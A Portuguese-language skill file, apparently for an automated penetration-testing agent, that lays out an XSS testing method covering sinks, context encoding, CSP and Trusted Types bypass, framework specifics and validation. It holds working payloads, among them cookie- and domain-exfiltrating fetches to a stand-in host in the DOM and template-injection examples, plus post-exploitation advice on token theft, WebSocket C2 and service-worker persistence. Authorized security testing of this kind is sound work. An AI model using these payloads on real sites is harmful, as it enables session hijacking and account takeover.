---
name: xss
description: Teste de XSS cobrindo vetores refletido, armazenado e DOM-based com técnicas de bypass de CSP
license: Apache-2.0
metadata:
  author: anubis
  category: exploit
  origin: strix-agents/vulnerabilities/xss.md
---

# XSS

> Uso autorizado apenas. Nada aqui se aplica fora do escopo/RoE carregado em
> ``anubis.guard``. Alvo fora de escopo = pare.

## Quando usar
Teste de XSS cobrindo vetores refletido, armazenado e DOM-based com técnicas de bypass de CSP

## Pré-requisitos / escopo
- Engajamento com escopo e autorização válidos (``anubis.guard.scope``); o alvo
  precisa estar in-scope antes de qualquer comando.
- Sandbox Kali ativo; proxy de evidência de pé quando houver tráfego HTTP.
- Perfil de ruído e budget definidos (``quiet``/``balanced``/``aggressive``).

## Procedimento
Cross-site scripting persiste porque as bordas de contexto, parser e framework são complexas. Trate toda string influenciada pelo usuário como não confiável até ela estar estritamente codificada para o sink exato e protegida por política de runtime (CSP/Trusted Types).

### Superfície de ataque

**Tipos**
- XSS refletido, armazenado e DOM-based em shells web/mobile/desktop

**Contextos**
- HTML, atributo, URL, JS, CSS, SVG/MathML, Markdown, PDF

**Frameworks**
- sinks de React/Vue/Angular/Svelte, template engines, SSR/ISR

**Defesas a contornar**
- CSP/Trusted Types, DOMPurify, auto-escaping de framework

### Pontos de injeção

**Render no servidor**
- Templates (Jinja/EJS/Handlebars), frameworks SSR, renderers de email/PDF

**Render no cliente**
- `innerHTML`/`outerHTML`/`insertAdjacentHTML`, template literals
- `dangerouslySetInnerHTML`, `v-html`, `$sce.trustAsHtml`, `{@html}` do Svelte

**URL/DOM**
- `location.hash`/`search`, `document.referrer`, base href, atributos `data-*`

**Eventos/handlers**
- `onerror`/`onload`/`onfocus`/`onclick` e handlers de URL `javascript:`

**Cross-contexto**
- payloads via postMessage, mensagens WebSocket, local/sessionStorage, IndexedDB

**Arquivo/metadados**
- nomes e EXIF de imagem/SVG/XML, documentos office processados no servidor/cliente

### Regras de codificação por contexto

- **Texto HTML**: codifique `< > & " '`
- **Valor de atributo**: codifique `" ' < > &` e garanta o atributo entre aspas; evite atributos sem aspas
- **URL/URL em JS**: codifique e valide o esquema (allowlist https/mailto/tel); proíba javascript/data
- **String JS**: escape aspas, backslashes e quebras de linha; prefira `JSON.stringify`
- **CSS**: evite injetar em style; sanitize nomes/valores de propriedade; cuidado com `url()` e `expression()`
- **SVG/MathML**: trate como conteúdo ativo; muitas tags executam via onload ou eventos de animação

### Vulnerabilidades-chave

#### XSS de DOM

**Fontes**
- `location.*` (hash/search), `document.referrer`, postMessage, storage, mensagens de service worker

**Sinks**
- `innerHTML`/`outerHTML`/`insertAdjacentHTML`, `document.write`
- `setAttribute`, `setTimeout`/`setInterval` com strings
- `eval`/`Function`, `new Worker` com URLs blob

**Padrão vulnerável**
```javascript
const q = new URLSearchParams(location.search).get('q');
results.innerHTML = `<li>${q}</li>`;
```
Exploit: `?q=<img src=x onerror=fetch('//x.tld/'+document.domain)>`

#### XSS de mutação

Explore os reparos do parser para transformar marcação de aparência segura em código executável (ex.: noscript, tags malformadas):
```html
<noscript><p title="</noscript><img src=x onerror=alert(1)>
<form><button formaction=javascript:alert(1)>
```

#### Injeção de template

Templates de servidor ou de cliente avaliando expressões (AngularJS legado, helpers do Handlebars, templates lodash):
```
{{constructor.constructor('fetch(`//x.tld?c=`+document.cookie)')()}}
```

#### Bypass de CSP

- Políticas fracas: nonces/hashes ausentes, wildcards, `data:` `blob:` permitidos, eventos inline permitidos
- Gadgets de script: endpoints JSONP, bibliotecas que expõem construtores de função
- Políticas frouxas de import maps ou modulepreload
- Injeção de tag base para reapontar URLs de script relativas
- Import dinâmico de módulo com origens permitidas

#### Bypass de Trusted Types

- Políticas customizadas que retornam strings não sanitizadas; abuse das whitelists de política
- Sinks não cobertos por Trusted Types (CSS, handlers de URL) e pivote via gadgets

### Payloads polyglot

Mantenha um conjunto compacto calibrado por contexto:
- **Nó HTML**: `<svg onload=alert(1)>`
- **Atributo com aspas**: `" autofocus onfocus=alert(1) x="`
- **Atributo sem aspas**: `onmouseover=alert(1)`
- **String JS**: `"-alert(1)-"`
- **URL**: `javascript:alert(1)`

### Específico por framework

#### React

- Sink primário: `dangerouslySetInnerHTML`
- Secundário: definir event handlers ou URLs a partir de input não confiável
- Padrões de bypass: HTML não sanitizado via bibliotecas; renderers customizados usando innerHTML

#### Vue

- Sinks: `v-html` e bindings dinâmicos de atributo
- Mismatches de hidratação SSR podem reinterpretar conteúdo

#### Angular

- Injeção de expressão legada (pré-1.6)
- APIs de trust do `$sce` mal usadas para permitir conteúdo do atacante

#### Svelte

- Sinks: `{@html}` e atributos dinâmicos

#### Markdown/Rich text

- Renderers muitas vezes permitem passthrough de HTML; plugins podem reativar HTML cru
- Sanitize pós-render; proíba HTML inline ou restrinja a uma whitelist segura

### Contextos especiais

#### E-mail

- A maioria dos clientes remove scripts mas permite CSS/conteúdo remoto
- Use truques de CSS/URL só se forem relevantes; não presuma execução de JS

#### PDF e documentos

- Engines de PDF podem executar JS em anotações ou links
- Teste `javascript:` em links e ações de submit

#### Upload de arquivos

- Uploads de SVG/HTML servidos com `text/html` ou `image/svg+xml` podem executar inline
- Verifique o content-type e `Content-Disposition: attachment`
- Bypasses de MIME misto e de sniffing; garanta `X-Content-Type-Options: nosniff`

### Pós-exploração

- Exfiltração de sessão/token: prefira fetch/XHR a image beacons pela confiabilidade
- Controle em tempo real: C2 via WebSocket com conjunto de comandos estrito
- Persistência: registro de service worker; reinjeção via localStorage/gadget de script
- Impacto: hijack de role, encadeamento com CSRF, port scan interno via fetch, overlays de phishing de credencial

### Metodologia de teste

1. **Identifique as fontes** - URL/query/hash/referrer, postMessage, storage, WebSocket, JSON do servidor
2. **Rastreie até os sinks** - Mapeie o fluxo de dados da fonte ao sink
3. **Classifique o contexto** - nó HTML, atributo, URL, bloco de script, event handler, eval-like em JS, CSS, SVG
4. **Avalie as defesas** - encoding de saída, sanitizer, CSP, Trusted Types, config do DOMPurify
5. **Monte os payloads** - payloads mínimos por contexto com variantes de encoding/espaçamento/caixa
6. **Multicanal** - teste em REST, GraphQL, WebSocket, SSE, service workers

### Validação

1. Entregue o payload mínimo e o contexto (tipo de sink) com evidência de DOM ou de rede antes/depois
2. Demonstre execução cross-browser quando for relevante ou explique o comportamento específico do parser
3. Mostre o bypass das defesas declaradas (configurações do sanitizer, CSP/Trusted Types) com prova
4. Quantifique o impacto além do alert: dados acessados, ação executada, persistência obtida

### Falsos positivos

- Conteúdo refletido codificado com segurança no contexto exato
- CSP com nonces/hashes e sem handlers inline/de evento
- Trusted Types aplicado nos sinks; DOMPurify em modo estrito com allowlists de URI
- Contextos scriptáveis desativados (sem passthrough de HTML, esquemas de URL seguros impostos)

### Impacto

- Hijack de sessão e roubo de credencial
- Account takeover via exfiltração de token
- Encadeamento com CSRF para ações que mudam estado
- Distribuição de malware e phishing
- Comprometimento persistente via service workers

### Dicas de operador

1. Comece pela classificação de contexto, não por força bruta de payload
2. Use instrumentação de DOM para logar o uso de sink; isso revela fluxos inesperados
3. Mantenha um conjunto pequeno e curado de payloads por contexto e itere com encodings
4. Valide defesas por inspeção de configuração e testes negativos
5. Prefira PoCs orientados a impacto (exfiltração, cadeia de CSRF) a alert boxes
6. Trate SVG/MathML como conteúdo ativo de primeira classe; teste separadamente
7. Reexecute os testes sob transportes e caminhos de render diferentes (SSR vs CSR vs hydration)
8. Teste CSP/Trusted Types como funcionalidade: tente violar a política e registre os relatórios de violação

### Resumo

Contexto + sink decidem a execução. Codifique para o contexto exato, verifique em runtime com CSP/Trusted Types e valide todo caminho de render alternativo. Payload pequeno com evidência forte vale mais que catálogo de payloads.

## Evidência a capturar
- Requisição e resposta HTTP verbatim (par request/response do proxy),
- PoC mínimo executável e os passos exatos de reprodução,
- Resultado observado que prova o impacto (dado vazado, execução, bypass).

## Saída esperada
Findings verificados (status ``verified``/``reproducible``) com severidade, CVSS, classificação OWASP e evidência vinculada.
